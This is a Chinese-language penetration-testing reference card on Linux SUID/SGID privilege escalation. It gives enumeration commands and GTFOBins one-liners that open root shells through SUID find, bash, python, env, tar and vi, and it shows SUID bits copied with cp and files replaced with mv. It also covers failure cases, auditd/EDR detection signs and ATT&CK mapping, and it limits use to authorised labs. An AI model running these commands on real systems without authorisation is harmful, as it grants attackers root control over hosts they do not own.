# SUID/SGID 二进制提权（R-KALI-190）

- 服务：Linux 本地 SUID/SGID 可执行文件 ｜ 端口：— ｜ 动作：枚举带 SUID/SGID 位的程序，按 GTFOBins 在授权靶场验证提权路径与失败边界 ｜ 工具：`find`、`bash`、`python`、`env`、`tar`、`vi`、`cp`、`mv` ｜ 适用系统与版本：Linux；findutils 4.11.0、bash 5.3、GNU tar 1.35、coreutils 9.12（具体 SUID 程序随发行版） ｜ 前提：仅限书面授权与隔离靶场；已获得低权限 shell；目标文件系统未 `nosuid`、SUID 程序可执行；只使用靶场自建或发行版自带程序，操作后按基线恢复 ｜ 占位符：`<SUID_BIN>`、`<SEARCH_ROOT>`、`<SRC_FILE>`、`<DEST_FILE>`、`<MOUNT>` ｜ 证据状态：文档核对

## 枚举 SUID/SGID

`find / -xdev -perm -4000 -type f 2>/dev/null`
条件：低权限 shell 中先枚举带 SUID 位的普通文件时使用；全盘扫描噪声高，可先用 `<SEARCH_ROOT>` 缩小范围。
作用：`-perm -4000` 要求 SUID 位存在（`/4000` 表示任意这些位之一，语义不同），`-type f` 排除目录，`-xdev` 不跨挂载点；结果与发行版基线比对，优先关注非标准路径与可写目录中的 SUID 程序。
`find / -xdev -perm -2000 -type f 2>/dev/null`
条件：需要同时检查 SGID 程序时使用；SGID 通常提升到文件所属组而非 root。
作用：`-perm -2000` 匹配 SGID 位；结合 `ls -l` 看属主/属组与权限，SGID 的利用面取决于所属组权限，不能直接等同于 root 提权。

## GTFOBins 高频 SUID 条目

`./find . -exec /bin/sh -p \; -quit`
条件：`<SUID_BIN>` 指向带 SUID 的 find（如当前目录的 `./find`）时使用；执行前用 `ls -l ./find` 确认 SUID 与属主。
作用：GTFOBins 的 find SUID 入口，`-exec /bin/sh -p` 以 find 的有效权限启动保留特权的 shell，`-quit` 只处理一个匹配；`/bin/sh` 是否为 bash/dash 会影响是否需要 `-p`，进入后用 `id` 核对 euid。
`bash -p`
条件：`bash` 带 SUID 位时使用；普通 bash 上执行只得到当前用户 shell，不会提权。
作用：`-p` 让 bash 保留有效 UID，不因 euid 与 ruid 不同而丢权；进入后 `id` 应显示 `euid=0`，`echo $0` 可确认解释器。
`python -c 'import os; os.execl("/bin/sh","sh")'`
条件：`python`/`python3` 带 SUID 位时使用；执行前用 `readlink -f $(command -v python)` 确认实际二进制。
作用：GTFOBins 的 python SUID shell 入口，`os.execl` 以当前有效权限替换为 `/bin/sh`；不同 `/bin/sh` 实现对 euid 处理不同，若 shell 丢权可改用 `os.setuid(0)` 后 `os.system("/bin/sh -p")` 并在靶场核对 `id`。
`env /bin/sh -p`
条件：`env` 带 SUID 位时使用；`env` 作为 SUID 程序会以有效权限启动子进程。
作用：GTFOBins 的 env SUID 入口，`/bin/sh -p` 保留特权；若目标 `/bin/sh` 不支持 `-p`，改用 `env bash -p` 或 `env python -c ...`。
`tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh`
条件：GNU tar 带 SUID 位时使用；BusyBox/BSD tar 不支持该 checkpoint 动作。
作用：GTFOBins 的 tar SUID 入口，`--checkpoint=1` 每处理一个文件触发一次 `--checkpoint-action=exec=/bin/sh`，以 tar 的有效权限执行 shell；进入后用 `id` 核对，非 GNU tar 会报未知选项。
`vi -c ':!/bin/sh' /dev/null`
条件：`vi`/`vim` 带 SUID 位且编译未禁用 shell 转义时使用；`vi` 与 `vim` 常为同一二进制或符号链接。
作用：GTFOBins 的 vi SUID shell 入口，`-c ':'` 执行 Ex 命令 `!` 启动 shell；若 `:!` 被限制，可试 `vi -c ':set shell=/bin/sh\ -p | shell'` 或 `vi -c ':terminal /bin/sh -p'`，都以靶场实际编译特性为准。

## 文件读写与权限复制（cp/mv）

`cp --attributes-only --preserve=all <SRC_FILE> <DEST_FILE>`
条件：`cp` 带 SUID 位、需要复制 SUID 属性到自建文件时使用；两步操作：先把自建程序放到 `<DEST_FILE>`，再从任一 SUID 程序复制属性。
作用：GTFOBins 的 cp privilege-escalation 入口，`--attributes-only` 只复制元数据不复制内容，`--preserve=all` 连同权限位一起复制，可让 `<DEST_FILE>` 获得 SUID 位；目标文件系统需支持权限位且未 `nosuid`，操作后恢复或删除副本。
`mv <SRC_FILE> <DEST_FILE>`
条件：`mv` 带 SUID 位、需要以有效权限移动/替换文件时使用；跨文件系统会退化为复制+删除，SUID 位可能被保留或清除。
作用：GTFOBins 的 mv privilege-escalation 入口，可移动受保护文件或替换目标路径；该操作会改动文件系统，执行前记录源/目标路径与哈希，结束后按基线恢复。

## 预期输出与失败分支

- SUID 枚举结果需与发行版基线比对；`/usr/bin/passwd`、`sudo`、`mount` 等系统程序属正常项，非标准目录、可写目录或用户家目录中的 SUID 程序优先排查。
- 文件系统挂载为 `nosuid` 时 SUID 位不生效；`noexec` 时二进制无法执行；容器内常见 `nosuid,nodev`，需先看 `findmnt -no OPTIONS <MOUNT>`。
- Linux 忽略脚本上的 SUID 位，只有二进制/ELF 或带解释器且内核支持的场景才生效；文件能力位（`getcap`）与 SUID 是两套机制，不要混为一谈。
- `bash`/`sh` 在 euid 与 ruid 不同时会丢权，必须 `-p`；dash/ash 行为随版本不同，进入 shell 后一律用 `id` 验证，不能只看命令返回 0。
- `python` 的 `os.execl` 是否保留 euid 取决于 `/bin/sh` 实现，失败时换 `os.setuid(0)`+`os.system("/bin/sh -p")`；`env`、`tar`、`vi` 的入口也依赖目标程序的编译特性与版本（GNU tar 才支持 checkpoint 动作，vi 可能禁用 `:!`）。
- `cp --attributes-only` 不复制文件内容，`<DEST_FILE>` 需事先存在且可写；`mv` 跨文件系统会复制后删除，SUID 位可能被清除，操作后核对 `ls -l` 与 `id`。
- 所有提权验证只限授权靶场；记录操作前后 `find -perm -4000` 基线与文件哈希，测试结束删除自建 SUID 文件并恢复原权限。

## 对应检测观测

- 枚举阶段：`find` 的 `-perm -4000`/`-2000` 命令行会进入 auditd `execve` 与 EDR 进程遥测；短时间大量文件访问与磁盘读可作为扫描线索。
- 执行阶段：低权限父进程启动 euid=0 的子进程、`bash -p`/`python -c`/`tar --checkpoint-action`/`vi -c ':!'` 等命令行特征；auditd `execve` 的 `uid`/`euid` 字段、`/proc/<pid>/status` 的 `Uid:` 与进程树可核对。
- 文件改动：`cp --attributes-only`/`mv` 会造成 SUID 位变化与文件替换，auditd `chmod`/`rename`、文件完整性监控与 `find -perm -4000` 基线差异可发现。
- ATT&CK：SUID/SGID 提权对应 T1548.001（Abuse Elevation Control Mechanism: Setuid and Setgid），SUID 枚举对应 T1083（File and Directory Discovery）。检测映射见 [Linux 提权检测映射](../../../../Linux/Linux与内核攻防/Linux提权/检测映射.md)。

## 来源与许可

- 项目自行补写，MIT 许可；本卡证据状态为 `文档核对`，未在真实主机枚举或执行 SUID 提权；所有命令仅限授权隔离靶场。
- GTFOBins：库内固定提交 `acd524623f9c406acedd2754ebd9c2431f3675ad`（2026-05-27），478 个条目，GPL-3.0；本卡按 `_gtfobins/find`、`bash`、`python`、`env`、`tar`、`vi`、`cp`、`mv` 的 `functions`/`contexts.suid` 原文核对，见 [GTFOBins 上游说明](../../../../Linux/Linux与内核攻防/Linux提权/上游原文/gtfobins/README.md) 与 [GTFOBins 条目结构与 SUID 上下文注释](../../../../Linux/Linux与内核攻防/Linux提权/拆解注释/GTFOBins条目结构与SUID上下文注释.md)。
- 工具版本：findutils 4.11.0（`find -perm`/`-xdev`）、bash 5.3（`-p` 与 `HISTFILE` 之外的历史无关）、GNU tar 1.35（`--checkpoint-action`）、coreutils 9.12（`cp --attributes-only`/`mv`）；与 GTFOBins 条目的 `version` 标注一致。
- 适用条件：Linux 发行版与容器；不同发行版的 SUID 基线、`/bin/sh` 实现、tar/vi 编译选项与挂载参数会影响结果，需在靶场按 `id`、`findmnt` 与实际输出复核；取得 2026-12-31 UTC。
